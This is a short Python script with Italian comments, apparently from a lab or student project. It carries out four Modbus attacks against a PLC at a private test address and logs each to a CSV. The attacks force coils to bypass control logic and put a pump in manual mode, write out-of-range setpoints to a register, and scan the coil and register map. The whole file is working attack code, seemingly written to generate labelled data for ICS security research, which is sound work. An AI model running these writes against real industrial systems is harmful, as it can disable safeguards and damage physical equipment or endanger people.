#!/usr/bin/env python3
"""Attacchi Modbus del progetto. Uso: python atk.py A1|A2|A3|A4"""
import csv, sys, time
from datetime import datetime, timezone
from pymodbus.client import ModbusTcpClient

PLC = "10.10.10.130"
LOG = "attacchi_log.csv"

def adesso():
    return datetime.now(timezone.utc).isoformat(timespec="microseconds")

def registra(attacco, descrizione, risposta):
    esito = "errore" if risposta.isError() else "ok"
    riga = [adesso(), attacco, descrizione, esito]
    with open(LOG, "a", newline="") as f:
        csv.writer(f).writerow(riga)
    print(*riga)

c = ModbusTcpClient(PLC, port=502, timeout=2)
c.connect()
a = sys.argv[1]
if a == "A1":    # bypass della logica: manutenzione + pompa manuale
    registra("A1", "FC5 coil 2 = 1", c.write_coil(2, True))
    time.sleep(1)
    registra("A1", "FC5 coil 3 = 1", c.write_coil(3, True))
elif a == "A2":  # setpoint fuori scala
    registra("A2", "FC6 registro 1 = 5000", c.write_register(1, 5000))
elif a == "A3":  # setpoint fuori range dall'HMI compromessa
    registra("A3", "FC6 registro 1 = 900", c.write_register(1, 900))
elif a == "A4":  # ricognizione della mappa
    registra("A4", "FC1 coil 0-99", c.read_coils(0, count=100))
    time.sleep(1)
    registra("A4", "FC3 registri 0-99", c.read_holding_registers(0, count=100))
c.close()
